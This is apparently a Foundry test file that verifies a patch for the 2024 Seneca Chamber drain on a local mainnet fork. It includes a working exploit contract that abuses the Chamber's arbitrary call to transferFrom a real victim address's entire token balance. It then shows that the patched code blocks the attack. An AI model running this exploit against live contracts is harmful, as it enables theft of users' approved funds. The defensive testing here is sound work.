// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Seneca Chamber (Feb 2024) arbitrary-call drain.
//
// The fix (patch/fix.diff): Chamber._call() also refuses any OPERATION_CALL whose
// callData starts with the transferFrom(address,address,uint256) selector, so the
// Chamber can no longer be made to spend the allowances users granted it.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/Chamber2.sol) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode. It is etched over the Chamber implementation 0x45e15d1e...,
// which the market clone 0x65c210c5... (an EIP-1167 proxy) delegatecalls into.
//
// Run offline: _shared/run_poc.sh 2024-02-Seneca_exp --match-path test/Seneca_patch.sol -vv

interface IChamber {
    function performOperations(uint8[] memory actions, uint256[] memory values, bytes[] memory datas)
        external
        payable
        returns (uint256 value1, uint256 value2);
}

interface IERC20Min {
    function balanceOf(address owner) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
}

IChamber constant CHAMBER = IChamber(0x65c210c59B43EB68112b7a4f75C8393C36491F06);
address constant CHAMBER_IMPL = 0x45e15d1e4F92f28A916F4f2971Ad9adc278e148B;
IERC20Min constant PT = IERC20Min(0xB05cABCd99cf9a73b19805edefC5f67CA5d1895E);
address constant VICTIM = 0x9CBF099ff424979439dFBa03F00B5961784c06ce;
uint8 constant OPERATION_CALL = 30;

/// The DeFiHackLabs attack from test/Seneca_exp.sol (testExploit()'s body), moved into
/// its own contract so it can run against both versions. Same as the Playground's
/// SenecaDrain: the drained PT goes to this contract.
contract SenecaAttacker {
    function run() external {
        uint256 amount = PT.balanceOf(VICTIM);
        bytes memory callData =
            abi.encodeWithSignature("transferFrom(address,address,uint256)", VICTIM, address(this), amount);
        bytes memory data = abi.encode(address(PT), callData, uint256(0), uint256(0), uint256(0));
        bytes[] memory datas = new bytes[](1);
        datas[0] = data;

        uint8[] memory actions = new uint8[](1);
        actions[0] = OPERATION_CALL;

        uint256[] memory values = new uint256[](1);
        values[0] = uint256(0);

        CHAMBER.performOperations(actions, values, datas);
    }
}

/// A stand-in for an honest helper (swapper / router) that a user composes into a batch.
contract HelperMock {
    uint256 public calls;

    function quote(uint256 x) external returns (uint256) {
        calls++;
        return x * 2;
    }
}

contract SenecaPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x45e15d1e4f92f28a916f4f2971ad9adc278e148b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_325_936);
        vm.label(address(CHAMBER), "Chamber (clone)");
        vm.label(CHAMBER_IMPL, "Chamber (implementation)");
        vm.label(address(PT), "PendlePrincipalToken");
        vm.label(VICTIM, "victim");
    }

    function _applyPatch() internal {
        vm.etch(CHAMBER_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _callOp(address callee, bytes memory callData, uint8 returnValues)
        internal
        returns (uint256 value1, uint256 value2)
    {
        bytes[] memory datas = new bytes[](1);
        datas[0] = abi.encode(callee, callData, false, false, returnValues);
        uint8[] memory actions = new uint8[](1);
        actions[0] = OPERATION_CALL;
        uint256[] memory values = new uint256[](1);
        return CHAMBER.performOperations(actions, values, datas);
    }

    /// Control: on the original code the attack sweeps the victim's whole PT balance.
    function test_vulnerable_exploitDrainsVictim() public {
        uint256 victimBefore = PT.balanceOf(VICTIM);
        SenecaAttacker attacker = new SenecaAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker PT", PT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: victim PT after", PT.balanceOf(VICTIM), 18);
        assertGt(victimBefore, 0, "victim holds PT at the fork block");
        assertEq(PT.balanceOf(address(attacker)), victimBefore, "attacker took the whole balance");
        assertEq(PT.balanceOf(VICTIM), 0, "victim emptied");
    }

    /// The patched Chamber: the same attack reverts and the victim keeps every PT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = PT.balanceOf(VICTIM);
        uint256 allowanceBefore = PT.allowance(VICTIM, address(CHAMBER));
        SenecaAttacker attacker = new SenecaAttacker();

        vm.expectRevert(bytes("Chamber: can't call"));
        attacker.run();

        emit log_named_decimal_uint("patched: victim PT before", victimBefore, 18);
        emit log_named_decimal_uint("patched: victim PT after", PT.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("patched: attacker PT", PT.balanceOf(address(attacker)), 18);
        assertEq(PT.balanceOf(VICTIM), victimBefore, "victim keeps its PT");
        assertEq(PT.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(PT.allowance(VICTIM, address(CHAMBER)), allowanceBefore, "allowance untouched");
    }

    /// OPERATION_CALL still composes with helper contracts and feeds their return value
    /// back into the batch, and read-only calls to a token still go through.
    function test_patched_operationCallStillWorksForHelpers() public {
        _applyPatch();
        HelperMock helper = new HelperMock();

        (uint256 value1,) = _callOp(address(helper), abi.encodeCall(HelperMock.quote, (21)), 1);
        assertEq(value1, 42, "helper return value forwarded as value1");
        assertEq(helper.calls(), 1, "helper was called once");

        (uint256 bal,) = _callOp(address(PT), abi.encodeCall(IERC20Min.balanceOf, (VICTIM)), 1);
        assertEq(bal, PT.balanceOf(VICTIM), "non-transferFrom call on a token still allowed");
        emit log_named_uint("patched: helper value1", value1);
        emit log_named_decimal_uint("patched: PT.balanceOf(victim) via OPERATION_CALL", bal, 18);
    }
}
